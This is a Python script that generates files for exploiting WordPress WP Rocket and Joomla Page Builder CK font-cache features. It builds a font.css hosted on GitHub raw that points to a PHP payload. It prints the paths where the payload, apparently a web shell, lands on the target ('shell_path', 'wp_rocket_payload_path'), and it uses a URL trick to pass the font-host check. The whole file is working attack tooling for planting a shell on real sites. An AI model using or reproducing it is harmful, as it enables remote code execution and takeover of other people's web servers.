#!/usr/bin/env python3
"""Generate font.css and callback-info.txt for a static GitHub raw callback.

The generated font.css points at a payload file in the same GitHub folder.
Upload font.css and the payload file to the same path in a public repository.
"""

from __future__ import annotations

import argparse
import pathlib
import urllib.parse

MARKER = "MY_CALLBACK_MARKER"
PAYLOAD = "payload.php"


def build_raw_base(args: argparse.Namespace) -> str:
    if args.raw_base:
        return args.raw_base.strip().rstrip("/")
    if not args.user or not args.repo:
        raise SystemExit("provide --raw-base or both --user and --repo")
    path = args.path.strip().strip("/")
    base = (
        f"https://raw.githubusercontent.com/{args.user}/{args.repo}"
        f"/refs/heads/{args.branch}"
    )
    return f"{base}/{path}" if path else base


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Generate a static GitHub raw font callback."
    )
    parser.add_argument(
        "--raw-base",
        help=(
            "raw folder URL, for example "
            "https://raw.githubusercontent.com/USER/REPO/refs/heads/main/my-callback"
        ),
    )
    parser.add_argument("--user", help="GitHub user or organisation")
    parser.add_argument("--repo", help="GitHub repository")
    parser.add_argument("--branch", default="main")
    parser.add_argument("--path", default="my-callback", help="folder inside the repo")
    parser.add_argument("--payload", default=PAYLOAD, help="payload filename")
    parser.add_argument("--blog-id", type=int, default=1, help="WordPress blog ID")
    parser.add_argument("--template", default="font.css.template")
    parser.add_argument("--output", default="font.css")
    parser.add_argument("--info", default="callback-info.txt")
    args = parser.parse_args()

    raw = build_raw_base(args)
    if not raw.startswith("https://"):
        raise SystemExit("raw base must start with https://")

    root = pathlib.Path(__file__).resolve().parent
    template = root / args.template
    if not template.exists():
        raise SystemExit(f"template not found: {template}")

    text = template.read_text(encoding="utf-8")
    text = text.replace("__RAW_BASE__", raw).replace("__PAYLOAD__", args.payload)
    (root / args.output).write_text(text, encoding="utf-8")

    payload_url = f"{raw}/{args.payload}"
    payload_path = urllib.parse.urlsplit(payload_url).path.lstrip("/")
    wp_path = (
        f"wp-content/cache/fonts/{args.blog_id}/google-fonts/fonts/{payload_path}"
    )
    shell_path = f"media/com_pagebuilderck/gfonts/{args.payload}"
    wp_css_url = f"{raw}/font.css?x=//fonts.googleapis.com/css#x.woff2"

    info = "\n".join(
        [
            f"raw_base={raw}",
            f"payload_url={payload_url}",
            f"marker={MARKER}",
            f"pagebuilderck_callback={raw}",
            f"pagebuilderck_shell_path={shell_path}",
            f"pagebuilderck_expected_title={MARKER}",
            f"wp_rocket_css_url={wp_css_url}",
            f"wp_rocket_payload_path={wp_path}",
            f"wp_rocket_verify_url=<target>/{wp_path}",
            "",
        ]
    )
    (root / args.info).write_text(info, encoding="utf-8")

    print(f"Wrote {root / args.output}")
    print(f"Wrote {root / args.info}")
    print(f"Raw base:            {raw}")
    print(f"Payload URL:         {payload_url}")
    print(f"Page Builder CK:     {raw}")
    print(f"WP Rocket CSS URL:   {wp_css_url}")
    print(f"WP Rocket write path: {wp_path}")
    print("Upload font.css and the payload file to the same GitHub folder.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
